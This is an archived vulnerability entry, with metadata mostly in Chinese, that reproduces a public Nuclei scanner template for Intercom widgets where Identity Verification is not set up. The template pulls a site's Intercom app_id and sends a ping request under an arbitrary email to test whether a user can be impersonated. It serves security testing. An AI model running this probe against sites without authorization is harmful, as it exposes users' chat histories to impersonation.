---
title: 'intercom-identity-misconfiguration: Intercom Identity Verification Misconfiguration'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Intercom Identity
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/intercom-identity-misconfiguration.yaml
biupoc_url: https://poc.biu.life/ti/BTb7RSyEno9RPUGPe1oX1yUDQzsfA73KSRFDtL7fIo_SP3Cjwuzlt4-UcP57Hiw-Fyn9_XPyDAOIHQaMLKafUMTtBcmY-MWN3sXtS36ATy4z
references:
- https://19whoami19.medium.com/uncovering-intercom-misconfigurations-from-ignored-widgets-to-high-impact-vulnerabilities-26115f9481ca
- https://pentest-tools.com/vulnerabilities-exploits/intercom-identity-verification-misconfiguration_26596
- https://medium.com/@hellother18/uncovering-a-vulnerability-in-intercom-widget-chat-configuration-e5633d06df60
- https://www.intercom.com/help/en/articles/7946878-what-is-identity-verification-deprecated
- https://github.com/MuhammadWaseem29/intercom-exploit
- https://www.intercom.com/help/en/articles/183-set-up-identity-verification-for-web-and-mobile-deprecated
- https://s4e.io/tools/intercom-security-misconfiguration-detection-scanner
- https://medium.com/@shahwarshah/uncovering-intercom-misconfigurations-how-small-mistakes-turn-chat-widgets-into-data-leaks-e93df065c61e
---

# intercom-identity-misconfiguration: Intercom Identity Verification Misconfiguration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BTb7RSyEno9RPUGPe1oX1yUDQzsfA73KSRFDtL7fIo_SP3Cjwuzlt4-UcP57Hiw-Fyn9_XPyDAOIHQaMLKafUMTtBcmY-MWN3sXtS36ATy4z) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Intercom Identity
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Identity Verification is not setup on the Intercom widget, allowing an attacker to impersonate a user and access their chat history.

## PoC

```yaml
id: intercom-identity-misconfiguration

info:
  name: Intercom Identity Verification Misconfiguration
  author: domwhewell-sage
  severity: medium
  description: |
    Identity Verification is not setup on the Intercom widget, allowing an attacker to impersonate a user and access their chat history.
  reference:
    - https://medium.com/@hellother18/uncovering-a-vulnerability-in-intercom-widget-chat-configuration-e5633d06df60
    - https://www.intercom.com/help/en/articles/183-set-up-identity-verification-for-web-and-mobile
  tags: intercom,unauth,exposure,misconfig,vuln

variables:
  user_email: "test@example.com"

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    max-redirects: 3

    matchers:
      - type: word
        words:
          - "app_id:"
          - "widget.intercom.io/widget"
        internal: true

    extractors:
      - type: regex
        name: intercom_app_id
        part: body
        group: 1
        regex:
          - 'app_id:\s*"([a-zA-Z0-9\-]+)"'
          - "widget\\.intercom\\.io/widget/([^\"']+)"
        internal: true

  - method: POST
    path:
      - "https://api-iam.intercom.io/messenger/web/ping"

    body: |
      app_id={{intercom_app_id}}&user_data={"email":"{{user_email}}"}

    matchers:
      - type: status
        status:
          - 200

    extractors:
      - type: dsl
        dsl:
          - Input
# digest: 4b0a00483046022100f22b59730698973f763149193ceed8b88c9eb74758bd353e31dae9f2befd54180221009a70fb307c93c17bfeb18811c39277e3f13989613e264608d751aff483854a56:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_intercom-identity-misconfiguration-intercom-identity-verification-misconfiguration.yaml`](../../pocs/2025/2025_intercom-identity-misconfiguration-intercom-identity-verification-misconfiguration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/intercom-identity-misconfiguration.yaml
- https://19whoami19.medium.com/uncovering-intercom-misconfigurations-from-ignored-widgets-to-high-impact-vulnerabilities-26115f9481ca
- https://pentest-tools.com/vulnerabilities-exploits/intercom-identity-verification-misconfiguration_26596
- https://medium.com/@hellother18/uncovering-a-vulnerability-in-intercom-widget-chat-configuration-e5633d06df60
- https://www.intercom.com/help/en/articles/7946878-what-is-identity-verification-deprecated
- https://github.com/MuhammadWaseem29/intercom-exploit
- https://www.intercom.com/help/en/articles/183-set-up-identity-verification-for-web-and-mobile-deprecated
- https://s4e.io/tools/intercom-security-misconfiguration-detection-scanner
- https://medium.com/@shahwarshah/uncovering-intercom-misconfigurations-how-small-mistakes-turn-chat-widgets-into-data-leaks-e93df065c61e
